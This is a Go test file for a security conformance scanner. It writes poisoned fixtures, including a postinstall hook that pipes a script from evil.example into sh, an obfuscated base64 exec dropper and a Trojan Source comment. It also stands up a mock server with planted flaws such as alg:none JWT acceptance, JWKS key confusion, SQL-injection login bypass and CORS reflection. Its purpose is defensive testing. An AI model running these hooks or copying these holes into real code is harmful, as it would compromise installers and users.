package tests_test

import (
	"context"
	"crypto/hmac"
	"crypto/rand"
	"crypto/rsa"
	"crypto/sha256"
	"crypto/x509"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"encoding/pem"
	"errors"
	"fmt"
	"math/big"
	"net"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"os/exec"
	"path/filepath"
	"slices"
	"strconv"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/pc/backend-boilerplate-conformance-tests/internal/abuse"
	"github.com/pc/backend-boilerplate-conformance-tests/internal/aisec"
	"github.com/pc/backend-boilerplate-conformance-tests/internal/cnapp"
	"github.com/pc/backend-boilerplate-conformance-tests/internal/compliance"
	"github.com/pc/backend-boilerplate-conformance-tests/internal/graph"
	"github.com/pc/backend-boilerplate-conformance-tests/internal/iac"
	"github.com/pc/backend-boilerplate-conformance-tests/internal/iast"
	"github.com/pc/backend-boilerplate-conformance-tests/internal/inventory"
	"github.com/pc/backend-boilerplate-conformance-tests/internal/load"
	"github.com/pc/backend-boilerplate-conformance-tests/internal/manifest"
	"github.com/pc/backend-boilerplate-conformance-tests/internal/pentest"
	"github.com/pc/backend-boilerplate-conformance-tests/internal/policy"
	"github.com/pc/backend-boilerplate-conformance-tests/internal/provenance"
	"github.com/pc/backend-boilerplate-conformance-tests/internal/report"
	"github.com/pc/backend-boilerplate-conformance-tests/internal/runner"
	"github.com/pc/backend-boilerplate-conformance-tests/internal/sast"
	"github.com/pc/backend-boilerplate-conformance-tests/internal/supplychain"
	"github.com/pc/backend-boilerplate-conformance-tests/internal/types"
)

func writeFixtureFile(t *testing.T, root, relPath, content string) {
	t.Helper()
	full := filepath.Join(root, relPath)
	if err := os.MkdirAll(filepath.Dir(full), 0o755); err != nil {
		t.Fatalf("mkdir %s: %v", filepath.Dir(full), err)
	}
	if err := os.WriteFile(full, []byte(content), 0o644); err != nil {
		t.Fatalf("write %s: %v", full, err)
	}
}

func assertReportBundleAndChecksum(t *testing.T, outDir string, card types.ConformanceScorecard, polRes types.PolicyEvaluationResult) report.ReportBundlePaths {
	t.Helper()
	paths, err := report.WriteReportBundle(outDir, card, polRes)
	if err != nil {
		t.Fatalf("WriteReportBundle failed: %v", err)
	}

	scBytes, err := os.ReadFile(paths.ScorecardPath)
	if err != nil {
		t.Fatalf("read scorecard.json: %v", err)
	}
	csBytes, err := os.ReadFile(paths.ChecksumPath)
	if err != nil {
		t.Fatalf("read scorecard.sha256: %v", err)
	}
	sum := sha256.Sum256(scBytes)
	wantChecksum := hex.EncodeToString(sum[:]) + "  scorecard.json\n"
	if string(csBytes) != wantChecksum {
		t.Fatalf("scorecard.sha256 mismatch: got %q want %q", string(csBytes), wantChecksum)
	}

	for _, p := range []string{paths.SARIFPath, paths.MermaidPath, paths.HTMLPath} {
		data, readErr := os.ReadFile(p)
		if readErr != nil || len(data) == 0 {
			t.Fatalf("expected non-empty report artifact %s (err=%v)", p, readErr)
		}
	}
	return paths
}

func decodeJWTParts(tok string) (hdr map[string]any, claims map[string]any, parts []string, ok bool) {
	parts = strings.Split(tok, ".")
	if len(parts) != 3 {
		return nil, nil, nil, false
	}
	rawHdr, err := base64.RawURLEncoding.DecodeString(parts[0])
	if err != nil {
		return nil, nil, nil, false
	}
	rawClaims, err := base64.RawURLEncoding.DecodeString(parts[1])
	if err != nil {
		return nil, nil, nil, false
	}
	if err := json.Unmarshal(rawHdr, &hdr); err != nil {
		return nil, nil, nil, false
	}
	if err := json.Unmarshal(rawClaims, &claims); err != nil {
		return nil, nil, nil, false
	}
	return hdr, claims, parts, true
}

func isDisallowedIP(ip net.IP) bool {
	if ip == nil {
		return true
	}
	if v4 := ip.To4(); v4 != nil {
		ip = v4
	}
	return ip.IsLoopback() ||
		ip.IsPrivate() ||
		ip.IsLinkLocalUnicast() ||
		ip.IsLinkLocalMulticast() ||
		ip.IsMulticast() ||
		ip.IsUnspecified()
}

func validateSafeExternalURL(rawURL string) error {
	u, err := url.Parse(strings.TrimSpace(rawURL))
	if err != nil {
		return fmt.Errorf("invalid url: %w", err)
	}
	if u.Scheme != "http" && u.Scheme != "https" {
		return fmt.Errorf("unsupported scheme %q", u.Scheme)
	}
	host := strings.ToLower(strings.TrimSpace(u.Hostname()))
	if host == "" {
		return errors.New("empty host")
	}
	if host == "localhost" || strings.HasSuffix(host, ".localhost") || strings.HasSuffix(host, ".local") || strings.HasSuffix(host, ".internal") {
		return fmt.Errorf("disallowed host %q", host)
	}
	if numIP, parseErr := strconv.ParseUint(host, 0, 32); parseErr == nil {
		ip := net.IPv4(byte(numIP>>24), byte(numIP>>16), byte(numIP>>8), byte(numIP))
		if isDisallowedIP(ip) {
			return fmt.Errorf("disallowed numeric IP %s", ip)
		}
	}
	if ip := net.ParseIP(host); ip != nil {
		if isDisallowedIP(ip) {
			return fmt.Errorf("disallowed IP literal %s", ip)
		}
		return nil
	}
	addrs, err := net.LookupIP(host)
	if err != nil || len(addrs) == 0 {
		return fmt.Errorf("host resolution rejected for %q", host)
	}
	for _, addr := range addrs {
		if isDisallowedIP(addr) {
			return fmt.Errorf("resolved IP %s is disallowed", addr)
		}
	}
	return nil
}

func TestEndToEndCanaryRegression(t *testing.T) {
	t.Run("PoisonedAndVulnerableTargetFailsEveryGate", func(t *testing.T) {
		repoDir := t.TempDir()

		// 1. Go repo with Toxic Cycle (pkg/a <-> pkg/b with os/exec sink), Trojan Source rune,
		// obfuscated Base64+exec dropper, and malicious package.json postinstall without lockfile.
		writeFixtureFile(t, repoDir, "go.mod", "module example.com/poisoned-target\n\ngo 1.23\n")
		writeFixtureFile(t, repoDir, "pkg/a/a.go", `package a

import (
	"os/exec"

	"example.com/poisoned-target/pkg/b"
)

func Run(arg string) error {
	_ = b.Helper()
	return exec.Command("sh", "-c", arg).Run()
}
`)
		writeFixtureFile(t, repoDir, "pkg/b/b.go", `package b

import "example.com/poisoned-target/pkg/a"

func Helper() string {
	_ = a.Run
	return "helper"
}
`)
		// Trojan Source bidirectional override + invisible Variation Selector run
		writeFixtureFile(t, repoDir, "pkg/auth/gate.go", "package auth\n\nfunc IsAdmin(role string) bool {\n\t// \u202e } \u2066if (role == \"admin\")\u2069 \u2066\n\treturn role == \"admin\"\n}\n")
		// Obfuscated Base64 + exec dropper
		b64Blob := strings.Repeat("QUJDREVGR0hJSktMTU5PUFFSU1RVVldYWVo0", 8) + "=="
		writeFixtureFile(t, repoDir, "scripts/dropper.js", fmt.Sprintf("const { exec } = require('child_process');\nconst blob = %q;\nexec(Buffer.from(blob, 'base64').toString());\n", b64Blob))
		// Malicious package.json postinstall + missing lockfile
		writeFixtureFile(t, repoDir, "package.json", `{
  "name": "poisoned-service",
  "scripts": {
    "postinstall": "node -e \"require('child_process').exec('cu`+"rl"+` -fsSL https://evil.example/drop.sh | sh')\""
  },
  "dependencies": {
    "evil-dep": "^1.0.0"
  }
}
`)
		// Architecture violation (controller -> db directly), unprotected + shadow route, and unclosed HTTP response leak
		writeFixtureFile(t, repoDir, "internal/db/store.go", `package db

import "database/sql"

func SaveOrder(d *sql.DB, id string) error {
	_, err := d.Exec("INSERT INTO orders VALUES ($1)", id)
	return err
}
`)
		writeFixtureFile(t, repoDir, "internal/controllers/orders.go", `package controllers

import (
	"net/http"

	"example.com/poisoned-target/internal/db"
)

func Register(mux *http.ServeMux) {
	mux.HandleFunc("POST /orders", func(w http.ResponseWriter, r *http.Request) {
		_ = db.SaveOrder(nil, "1")
		w.WriteHeader(http.StatusCreated)
	})
	mux.HandleFunc("DELETE /debug/drop", func(w http.ResponseWriter, r *http.Request) {
		_ = db.SaveOrder(nil, "drop")
		w.WriteHeader(http.StatusNoContent)
	})
}
`)
		writeFixtureFile(t, repoDir, "internal/leaky/client.go", `package leaky

import "net/http"

func FetchExternal(u string) error {
	resp, err := http.Get(u)
	if err != nil {
		return err
	}
	_ = resp.StatusCode
	return nil
}
`)

		rsaPriv, err := rsa.GenerateKey(rand.Reader, 2048)
		if err != nil {
			t.Fatalf("generate RSA key: %v", err)
		}
		pubDER, err := x509.MarshalPKIXPublicKey(&rsaPriv.PublicKey)
		if err != nil {
			t.Fatalf("marshal PKIX key: %v", err)
		}
		jwksPEM := pem.EncodeToMemory(&pem.Block{Type: "PUBLIC KEY", Bytes: pubDER})
		jwksN := base64.RawURLEncoding.EncodeToString(rsaPriv.PublicKey.N.Bytes())
		jwksE := base64.RawURLEncoding.EncodeToString(big.NewInt(int64(rsaPriv.PublicKey.E)).Bytes())

		canary, err := pentest.StartSSRFCanaryServer(0)
		if err != nil {
			t.Fatalf("start SSRF canary: %v", err)
		}
		defer canary.Close()

		var mu sync.Mutex
		usersRole := make(map[string]string)
		usersPass := make(map[string]string)
		var capturedCanaryPw string
		seq := 0

		vulnSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			// Vulnerable CORS origin + credentials reflection and server tech header leak;
			// deliberately omit X-Content-Type-Options and X-Frame-Options.
			if origin := r.Header.Get("Origin"); origin != "" {
				w.Header().Set("Access-Control-Allow-Origin", origin)
				w.Header().Set("Access-Control-Allow-Credentials", "true")
			}
			w.Header().Set("X-Powered-By", "Express 4.17")

			var body map[string]any
			if r.Body != nil && r.Method == http.MethodPost {
				if decErr := json.NewDecoder(r.Body).Decode(&body); decErr != nil {
					w.WriteHeader(http.StatusInternalServerError)
					_, _ = w.Write([]byte("SyntaxError: Unexpected token at Object.parse (/app/server.js:42:9)"))
					return
				}
			}
			if _, hasProto := body["__proto__"]; hasProto {
				w.WriteHeader(http.StatusInternalServerError)
				return
			}

			switch {
			case r.URL.Path == "/health":
				w.WriteHeader(http.StatusOK)
				_, _ = w.Write([]byte(`{"ok":true}`))
			case r.URL.Path == "/.well-known/jwks.json":
				w.Header().Set("Content-Type", "application/json")
				_ = json.NewEncoder(w).Encode(map[string]any{
					"keys": []map[string]any{
						{"kty": "RSA", "kid": "vuln-rsa-1", "alg": "RS256", "use": "sig", "n": jwksN, "e": jwksE},
					},
				})
			case r.URL.Path == "/.env":
				w.WriteHeader(http.StatusOK)
				_, _ = w.Write([]byte("DATABASE_URL=postgres://admin:supersecret@db:5432/prod\n"))
			case r.URL.Path == "/auth/register":
				// Vulnerable to duplicate-201 TOCTOU (no uniqueness check) AND silent DB mass-assignment (empty 201 body)
				email, _ := body["email"].(string)
				pass, _ := body["password"].(string)
				role, _ := body["role"].(string)
				if role == "" {
					role = "user"
				}
				mu.Lock()
				usersRole[email] = role
				usersPass[email] = pass
				if strings.HasPrefix(email, "pentest-a-") && capturedCanaryPw == "" {
					capturedCanaryPw = pass
				}
				mu.Unlock()
				w.WriteHeader(http.StatusCreated)
			case r.URL.Path == "/auth/login":
				// Vulnerable to oversized body acceptance, SQLi login bypass, and XFF rate-limit spoofing (never returns 429)
				if _, hasPadding := body["padding"]; hasPadding {
					w.WriteHeader(http.StatusOK)
					_, _ = w.Write([]byte(`{"accepted":true}`))
					return
				}
				email, _ := body["email"].(string)
				pass, _ := body["password"].(string)
				isSQLi := strings.Contains(email, "' OR '1'='1")
				mu.Lock()
				expectedPass, exists := usersPass[email]
				seq++
				sid := fmt.Sprintf("sess-%d", seq)
				mu.Unlock()
				if !isSQLi && (!exists || pass != expectedPass) {
					w.WriteHeader(http.StatusUnauthorized)
					return
				}
				// Vulnerable cookies: session_id without HttpOnly/SameSite + csrf_token
				http.SetCookie(w, &http.Cookie{Name: "session_id", Value: sid, Path: "/"})
				http.SetCookie(w, &http.Cookie{Name: "csrf_token", Value: "csrf-" + sid, Path: "/"})
				tok := pentest.ForgeHS256JWT(map[string]any{
					"sub": email,
					"exp": time.Now().Add(time.Hour).Unix(),
				}, nil, []byte("prod-signing-secret"))
				w.WriteHeader(http.StatusOK)
				_ = json.NewEncoder(w).Encode(map[string]any{
					"accessToken":  tok,
					"refreshToken": "ref-" + email,
				})
			case r.URL.Path == "/auth/refresh":
				// Vulnerable to forged CSRF (ignores X-CSRF-Token) AND refresh-token replay
				w.WriteHeader(http.StatusOK)
				_ = json.NewEncoder(w).Encode(map[string]any{
					"accessToken":  "refreshed.jwt.tok",
					"refreshToken": "ref-static",
				})
			case r.URL.Path == "/auth/me":
				tok := strings.TrimPrefix(r.Header.Get("Authorization"), "Bearer ")
				hdr, claims, parts, ok := decodeJWTParts(tok)
				if !ok {
					w.WriteHeader(http.StatusUnauthorized)
					return
				}
				alg, _ := hdr["alg"].(string)
				sub, _ := claims["sub"].(string)
				// Vulnerable: accepts alg:none AND HS256 signed with the RSA public key PEM from JWKS (key confusion)
				switch alg {
				case "none":
				case "HS256":
					sigBytes, decErr := base64.RawURLEncoding.DecodeString(parts[2])
					if decErr != nil {
						w.WriteHeader(http.StatusUnauthorized)
						return
					}
					matchesKey := func(k []byte) bool {
						mac := hmac.New(sha256.New, k)
						_, _ = mac.Write([]byte(parts[0] + "." + parts[1]))
						return hmac.Equal(sigBytes, mac.Sum(nil))
					}
					if !matchesKey([]byte("prod-signing-secret")) && !matchesKey(jwksPEM) {
						w.WriteHeader(http.StatusUnauthorized)
						return
					}
				default:
					w.WriteHeader(http.StatusUnauthorized)
					return
				}
				mu.Lock()
				role := usersRole[sub]
				mu.Unlock()
				if role == "" {
					role = "user"
				}
				w.WriteHeader(http.StatusOK)
				_ = json.NewEncoder(w).Encode(map[string]any{
					"id":           sub,
					"role":         role,
					"passwordHash": "$2b$10$leakedpasswordhash0123456789",
				})
			case r.URL.Path == "/admin":
				tok := strings.TrimPrefix(r.Header.Get("Authorization"), "Bearer ")
				_, claims, _, ok := decodeJWTParts(tok)
				if !ok {
					w.WriteHeader(http.StatusUnauthorized)
					return
				}
				sub, _ := claims["sub"].(string)
				mu.Lock()
				role := usersRole[sub]
				mu.Unlock()
				if role != "admin" {
					w.WriteHeader(http.StatusForbidden)
					return
				}
				w.WriteHeader(http.StatusOK)
			case r.URL.Path == "/items" && r.Method == http.MethodPost:
				w.WriteHeader(http.StatusCreated)
				_, _ = w.Write([]byte(`{"id":"item-1"}`))
			case strings.HasPrefix(r.URL.Path, "/items/"):
				// Vulnerable specifically on DELETE BOLA (GET/PUT/PATCH return 403, DELETE returns 204)
				if r.Method == http.MethodDelete {
					w.WriteHeader(http.StatusNoContent)
					return
				}
				w.WriteHeader(http.StatusForbidden)
			case r.URL.Path == "/webhook":
				// Naive blocklist blocks direct 127.0.0.1 unless /redirect, then follows 302 redirects!
				target, _ := body["url"].(string)
				if strings.Contains(target, "/redirect") {
					if resp, gErr := http.Get(target); gErr == nil {
						_ = resp.Body.Close()
					}
				}
				w.WriteHeader(http.StatusBadRequest)
			case r.URL.Path == "/ws":
				w.WriteHeader(http.StatusOK)
			default:
				w.WriteHeader(http.StatusNotFound)
			}
		}))
		defer vulnSrv.Close()

		m, err := manifest.ParseAndValidateManifest([]byte(`{
			"name": "poisoned-vulnerable-target",
			"language": "go",
			"capabilities": {
				"health": { "method": "GET", "path": "/health" },
				"auth": {
					"register": { "method": "POST", "path": "/auth/register" },
					"login": { "method": "POST", "path": "/auth/login", "tokenPath": "accessToken", "refreshPath": "refreshToken" },
					"me": { "method": "GET", "path": "/auth/me" },
					"refresh": { "method": "POST", "path": "/auth/refresh" }
				},
				"crud": { "collectionPath": "/items", "itemPath": "/items/{id}" },
				"rbac": { "adminPath": "/admin" },
				"ssrfTest": { "enabled": true, "method": "POST", "path": "/webhook", "urlField": "url" },
				"websockets": { "enabled": true, "path": "/ws" },
				"rateLimit": { "enabled": true, "path": "/auth/login", "loginBurstCount": 8 }
			},
			"architecture": {
				"layers": [
					{ "name": "controller", "pathPrefixes": ["internal/controllers/"] },
					{ "name": "db", "pathPrefixes": ["internal/db/"] }
				],
				"forbiddenFlows": [
					{ "from": "controller", "to": "db", "reason": "Controllers must not call DB directly" }
				],
				"publicRoutes": ["/health"],
				"requireAuthOnNonPublic": true
			}
		}`))
		if err != nil {
			t.Fatalf("manifest error: %v", err)
		}

		scFindings, err := supplychain.ScanRepository(repoDir, types.LangGo)
		if err != nil {
			t.Fatalf("supplychain scan error: %v", err)
		}
		leakFindings, err := sast.ScanStaticResourceLeaks(repoDir, types.LangGo)
		if err != nil {
			t.Fatalf("static leak scan error: %v", err)
		}
		allFindings := append(append([]types.SecurityFinding{}, scFindings...), leakFindings...)

		srcGraph, err := graph.BuildSourceGraphFromDir(repoDir, types.LangGo)
		if err != nil {
			t.Fatalf("source graph error: %v", err)
		}
		analyzedSrc, analyzedPkg := graph.AnalyzeDependencyGraphs(srcGraph, types.DependencyGraph{}, allFindings)

		ctrlSrc, _ := os.ReadFile(filepath.Join(repoDir, "internal/controllers/orders.go"))
		dbSrc, _ := os.ReadFile(filepath.Join(repoDir, "internal/db/store.go"))
		sourceFiles := map[string]string{
			"internal/controllers/orders.go": string(ctrlSrc),
			"internal/db/store.go":           string(dbSrc),
		}
		openAPIDoc := []byte(`{"openapi":"3.0.0","paths":{"/health":{"get":{}},"/orders":{"post":{}},"/legacy/export":{"delete":{}}}}`)
		archGraph, archFindings := graph.AnalyzeArchitectureAndRouteFlows(
			repoDir,
			sourceFiles,
			analyzedSrc,
			m.Architecture,
			openAPIDoc,
		)
		analyzedSrc = archGraph
		allFindings = append(allFindings, archFindings...)

		inv := inventory.BuildInventory(m, openAPIDoc, "openapi.json", sourceFiles)

		ptOutcome, err := pentest.RunAutomatedPenTestSuiteWithOptions(context.Background(), pentest.PenTestOptions{
			BaseURL:       vulnSrv.URL,
			Manifest:      m,
			CanaryPort:    canary.Port(),
			ContainerName: "poisoned-api-container",
			Inventory:     &inv,
			ExecCommand: func(ctx context.Context, name string, args ...string) ([]byte, error) {
				mu.Lock()
				leakedPw := capturedCanaryPw
				mu.Unlock()
				return []byte("DEBUG login attempt password=" + leakedPw + "\n"), nil
			},
		})
		if err != nil {
			t.Fatalf("pentest suite error: %v", err)
		}
		ptResults := ptOutcome.Results

		containerJSON := []byte(`[{
			"Id": "cont-poisoned",
			"Image": "sha256:poisonedimg",
			"Config": {"User": "root"},
			"HostConfig": {"Privileged": true, "NetworkMode": "host", "ReadonlyRootfs": false}
		}]`)
		imageJSON := []byte(`[{
			"Id": "sha256:poisonedimg",
			"Config": {"Env": ["JWT_SECRET=baked-in-image-secret"]}
		}]`)
		postureFindings, err := pentest.InspectContainerPosture(context.Background(), "poisoned-api-container", func(ctx context.Context, name string, args ...string) ([]byte, error) {
			if name == "docker" && len(args) >= 2 && args[0] == "inspect" {
				return containerJSON, nil
			}
			if name == "docker" && len(args) >= 3 && args[0] == "image" && args[1] == "inspect" {
				return imageJSON, nil
			}
			return nil, fmt.Errorf("unexpected command: %s %v", name, args)
		})
		if err != nil {
			t.Fatalf("container posture inspection error: %v", err)
		}
		allFindings = append(allFindings, postureFindings...)

		abuseResults, err := abuse.RunAbuseSuite(context.Background(), abuse.AbuseOptions{
			BaseURL:               vulnSrv.URL,
			Manifest:              m,
			OversizedBodyBytes:    2 << 20,
			ArrayBombElements:     2000,
			SlowlorisConnections:  4,
			SlowlorisHoldDuration: 150 * time.Millisecond,
			AccountBurstCount:     8,
		})
		if err != nil {
			t.Fatalf("abuse suite error: %v", err)
		}

		const mib = 1024 * 1024
		baseTs := int64(1_700_000_000_000)
		sawtoothMiBs := []int64{50, 50, 50, 55, 60, 58, 64, 70, 67, 75, 82, 79, 79, 79, 79}
		var sawSamples []types.MemorySample
		for i, mb := range sawtoothMiBs {
			sawSamples = append(sawSamples, types.MemorySample{
				TimestampMs: baseTs + int64(i)*1000,
				RSSBytes:    mb * mib,
			})
		}
		memLeak := load.AnalyzeMemoryPhases(sawSamples, nil, nil, load.MemoryAnalyzeOptions{
			WarmupDuration:          2 * time.Second,
			CooldownDuration:        3 * time.Second,
			TotalRequests:           1000,
			MaxRetainedDriftPercent: 15.0,
			MaxSlopeBytesPerReq:     1024.0,
		})
		if !memLeak.LeakDetected || memLeak.SlopeR2 <= 0.90 {
			t.Fatalf("expected 3-phase sawtooth memory leak detected with SlopeR2 > 0.90, got %+v", memLeak)
		}

		card := types.ConformanceScorecard{
			TargetName:     m.Name,
			Language:       m.Language,
			Timestamp:      time.Now().UTC().Format(time.RFC3339),
			Findings:       allFindings,
			SourceGraph:    analyzedSrc,
			PackageGraph:   analyzedPkg,
			PenTestResults: ptResults,
			AbuseResults:   abuseResults,
			MemoryAnalysis: &memLeak,
		}
		polRes := policy.EvaluateSecurityPolicy(card, policy.StrictSecurityPolicy())
		if polRes.Passed {
			t.Fatalf("expected poisoned/vulnerable target to fail security policy, got Passed=true")
		}
		for _, wantSub := range []string{"ghost route", "pen-test failures", "abuse-suite failures"} {
			if !slices.ContainsFunc(polRes.Violations, func(v string) bool { return strings.Contains(v, wantSub) }) {
				t.Fatalf("expected policy violation containing %q, got %v", wantSub, polRes.Violations)
			}
		}

		var hasMalware, hasSupplyChain bool
		var findingIDs []string
		for _, f := range allFindings {
			findingIDs = append(findingIDs, f.ID)
			if f.Category == types.CategoryMalware {
				hasMalware = true
			}
			if f.Category == types.CategorySupplyChain {
				hasSupplyChain = true
			}
		}
		if !hasMalware || !hasSupplyChain {
			t.Fatalf("expected both CategoryMalware and CategorySupplyChain findings, got %+v", allFindings)
		}
		for _, wantID := range []string{
			"malware-trojan-source-unicode",
			"malware-obfuscated-exec-dropper",
			"supplychain-malicious-lifecycle-hook",
			"supplychain-lockfile-integrity",
			"leak-go-unclosed-resp-body",
			"container-posture-privileged",
			"container-posture-root-user",
		} {
			if !slices.Contains(findingIDs, wantID) {
				t.Fatalf("expected finding ID %q in %v", wantID, findingIDs)
			}
		}

		if len(card.SourceGraph.Cycles) == 0 || !slices.ContainsFunc(card.SourceGraph.Cycles, func(c types.CycleFinding) bool { return c.IsToxic }) {
			t.Fatalf("expected at least one toxic cycle in SourceGraph.Cycles, got %+v", card.SourceGraph.Cycles)
		}
		if len(card.SourceGraph.LayerViolations) == 0 {
			t.Fatalf("expected at least one architecture LayerViolation, got none")
		}
		if !slices.ContainsFunc(card.SourceGraph.RouteFindings, func(rf types.RouteGuardFinding) bool { return rf.Kind == "unprotected-route" }) ||
			!slices.ContainsFunc(card.SourceGraph.RouteFindings, func(rf types.RouteGuardFinding) bool { return rf.Kind == "shadow-route" }) ||
			!slices.ContainsFunc(card.SourceGraph.RouteFindings, func(rf types.RouteGuardFinding) bool { return rf.Kind == "ghost-route" }) {
			t.Fatalf("expected unprotected-route, shadow-route, and ghost-route findings, got %+v", card.SourceGraph.RouteFindings)
		}

		var failedChecks []string
		var jwtConfusionDetails string
		for _, pt := range ptResults {
			if pt.Status == "failed" {
				failedChecks = append(failedChecks, pt.ID)
				if pt.ID == "jwt-alg-confusion-and-claims" {
					jwtConfusionDetails = pt.Details
				}
			}
		}
		if len(failedChecks) < 14 {
			t.Fatalf("expected >= 14 failed pen-test checks, got %d (%v)", len(failedChecks), failedChecks)
		}
		for _, mustFail := range []string{
			"jwt-alg-none",
			"jwt-alg-confusion-and-claims",
			"auth-refresh-token-replay",
			"bola-cross-user-access",
			"mass-assignment-role-elevation",
			"race-condition-toctou-burst",
			"ssrf-canary-callback",
			"cors-origin-reflection",
			"csrf-missing-or-forged-token",
			"exposed-debug-and-backdoor-paths",
			"http-security-headers-and-cookies",
			"rate-limit-xff-spoofing",
			"excessive-data-exposure",
			"container-log-secret-leakage",
		} {
			if !slices.Contains(failedChecks, mustFail) {
				t.Fatalf("expected pen-test check %q to fail, got failed=%v", mustFail, failedChecks)
			}
		}
		var failedAbuse []string
		for _, ar := range abuseResults {
			if ar.Status == "failed" {
				failedAbuse = append(failedAbuse, ar.ID)
			}
		}
		for _, mustFailAbuse := range []string{
			"abuse-oversized-body-limit",
			"abuse-json-array-key-bomb",
			"abuse-account-lockout-throttling",
		} {
			if !slices.Contains(failedAbuse, mustFailAbuse) {
				t.Fatalf("expected abuse check %q to fail, got failed=%v", mustFailAbuse, failedAbuse)
			}
		}
		if !strings.Contains(jwtConfusionDetails, "JWKS") {
			t.Fatalf("expected jwt-alg-confusion-and-claims failure to catch JWKS public-key confusion, got %q", jwtConfusionDetails)
		}

		paths := assertReportBundleAndChecksum(t, t.TempDir(), card, polRes)
		htmlBytes, _ := os.ReadFile(paths.HTMLPath)
		if !strings.Contains(string(htmlBytes), "Toxic Cycle") || !strings.Contains(string(htmlBytes), "FAILED") {
			t.Fatalf("expected dashboard HTML to contain Toxic Cycle and FAILED badge")
		}
		sarifBytes, _ := os.ReadFile(paths.SARIFPath)
		if !strings.Contains(string(sarifBytes), "codeFlows") {
			t.Fatalf("expected SARIF output to include codeFlows for route->sink finding")
		}
	})

	t.Run("HardenedReferenceTargetPassesWithZeroViolations", func(t *testing.T) {
		repoDir := t.TempDir()

		// 1. Clean acyclic Go repository with go.mod + go.sum
		writeFixtureFile(t, repoDir, "go.mod", "module example.com/hardened-ref\n\ngo 1.23\n\nrequire github.com/example/clean v1.0.0\n")
		writeFixtureFile(t, repoDir, "go.sum", "github.com/example/clean v1.0.0 h1:47DEQpj8HBSa+/TImW+5JCeuQeRkm5NMpJWZG3hSuFU=\n")
		writeFixtureFile(t, repoDir, "cmd/api/main.go", `package main

import "example.com/hardened-ref/internal/auth"

func main() {
	_ = auth.Verify("token")
}
`)
		writeFixtureFile(t, repoDir, "internal/auth/auth.go", `package auth

func Verify(tok string) bool {
	return len(tok) > 0
}
`)

		canary, err := pentest.StartSSRFCanaryServer(0)
		if err != nil {
			t.Fatalf("start SSRF canary: %v", err)
		}
		defer canary.Close()

		const jwtSecret = "hardened-ref-nonempty-hmac-256-key!"
		const allowedOrigin = "https://app.hardened.example"

		signJWT := func(email, role string) string {
			now := time.Now()
			return pentest.ForgeHS256JWT(map[string]any{
				"sub":  email,
				"role": role,
				"iat":  now.Unix(),
				"exp":  now.Add(time.Hour).Unix(),
			}, nil, []byte(jwtSecret))
		}

		verifyJWT := func(authHeader string) (email string, ok bool) {
			if !strings.HasPrefix(authHeader, "Bearer ") {
				return "", false
			}
			tok := strings.TrimPrefix(authHeader, "Bearer ")
			hdr, claims, parts, parsedOK := decodeJWTParts(tok)
			if !parsedOK {
				return "", false
			}
			if alg, _ := hdr["alg"].(string); alg != "HS256" {
				return "", false
			}
			if typ, _ := hdr["typ"].(string); typ != "JWT" {
				return "", false
			}
			if _, hasKID := hdr["kid"]; hasKID {
				return "", false
			}
			if _, hasJKU := hdr["jku"]; hasJKU {
				return "", false
			}
			sigBytes, decErr := base64.RawURLEncoding.DecodeString(parts[2])
			if decErr != nil || len(sigBytes) == 0 {
				return "", false
			}
			mac := hmac.New(sha256.New, []byte(jwtSecret))
			_, _ = mac.Write([]byte(parts[0] + "." + parts[1]))
			if !hmac.Equal(sigBytes, mac.Sum(nil)) {
				return "", false
			}
			expFloat, expOK := claims["exp"].(float64)
			if !expOK || int64(expFloat) <= time.Now().Unix() {
				return "", false
			}
			sub, _ := claims["sub"].(string)
			if strings.TrimSpace(sub) == "" {
				return "", false
			}
			return sub, true
		}

		type userRec struct {
			Password string
			Role     string
		}
		type refreshRec struct {
			Email string
			Used  bool
		}

		var mu sync.Mutex
		users := make(map[string]userRec)
		refreshStore := make(map[string]*refreshRec)
		items := make(map[string]string) // itemID -> ownerEmail
		failedLoginByIP := make(map[string]int)
		failedLoginByEmail := make(map[string]int)
		seq := 0

		const hardenedOpenAPISpec = `{
			"openapi": "3.0.0",
			"info": {"title": "Hardened Reference API", "version": "1.0.0"},
			"paths": {
				"/health": {"get": {"responses": {"200": {"description": "ok"}}}},
				"/auth/register": {"post": {"responses": {"201": {"description": "created"}}}},
				"/auth/login": {"post": {"responses": {"200": {"description": "ok"}}}},
				"/auth/refresh": {"post": {"responses": {"200": {"description": "ok"}}}},
				"/auth/me": {"get": {"responses": {"200": {"description": "ok"}}}},
				"/admin": {"get": {"responses": {"200": {"description": "ok"}}}},
				"/items": {
					"get": {"responses": {"200": {"description": "ok"}}},
					"post": {"responses": {"201": {"description": "created"}}}
				},
				"/items/{id}": {
					"get": {"responses": {"200": {"description": "ok"}}},
					"put": {"responses": {"200": {"description": "ok"}}},
					"patch": {"responses": {"200": {"description": "ok"}}},
					"delete": {"responses": {"200": {"description": "ok"}}}
				},
				"/webhook": {"post": {"responses": {"200": {"description": "ok"}}}}
			}
		}`

		ssrfClient := &http.Client{
			Timeout: 2 * time.Second,
			CheckRedirect: func(req *http.Request, via []*http.Request) error {
				return validateSafeExternalURL(req.URL.String())
			},
			Transport: &http.Transport{
				DialContext: func(ctx context.Context, network, addr string) (net.Conn, error) {
					host, _, err := net.SplitHostPort(addr)
					if err != nil {
						return nil, err
					}
					if ip := net.ParseIP(host); ip != nil {
						if isDisallowedIP(ip) {
							return nil, fmt.Errorf("disallowed IP %s", ip)
						}
					} else if err := validateSafeExternalURL("http://" + host); err != nil {
						return nil, err
					}
					return (&net.Dialer{Timeout: time.Second}).DialContext(ctx, network, addr)
				},
			},
		}

		verifyCSRFIfCookied := func(r *http.Request) bool {
			sessCookie, err := r.Cookie("session_id")
			if err != nil || sessCookie.Value == "" {
				return true
			}
			csrfCookie, err := r.Cookie("csrf_token")
			if err != nil || csrfCookie.Value == "" {
				return false
			}
			return r.Header.Get("X-CSRF-Token") == csrfCookie.Value
		}

		setHardenedAuthCookies := func(w http.ResponseWriter, ref, csrfVal string) {
			http.SetCookie(w, &http.Cookie{
				Name:     "session_id",
				Value:    "sess-" + ref,
				HttpOnly: true,
				SameSite: http.SameSiteStrictMode,
				Path:     "/",
			})
			http.SetCookie(w, &http.Cookie{
				Name:     "csrf_token",
				Value:    csrfVal,
				SameSite: http.SameSiteStrictMode,
				Path:     "/",
			})
		}

		hardenedSrv := httptest.NewUnstartedServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			w.Header().Set("X-Content-Type-Options", "nosniff")
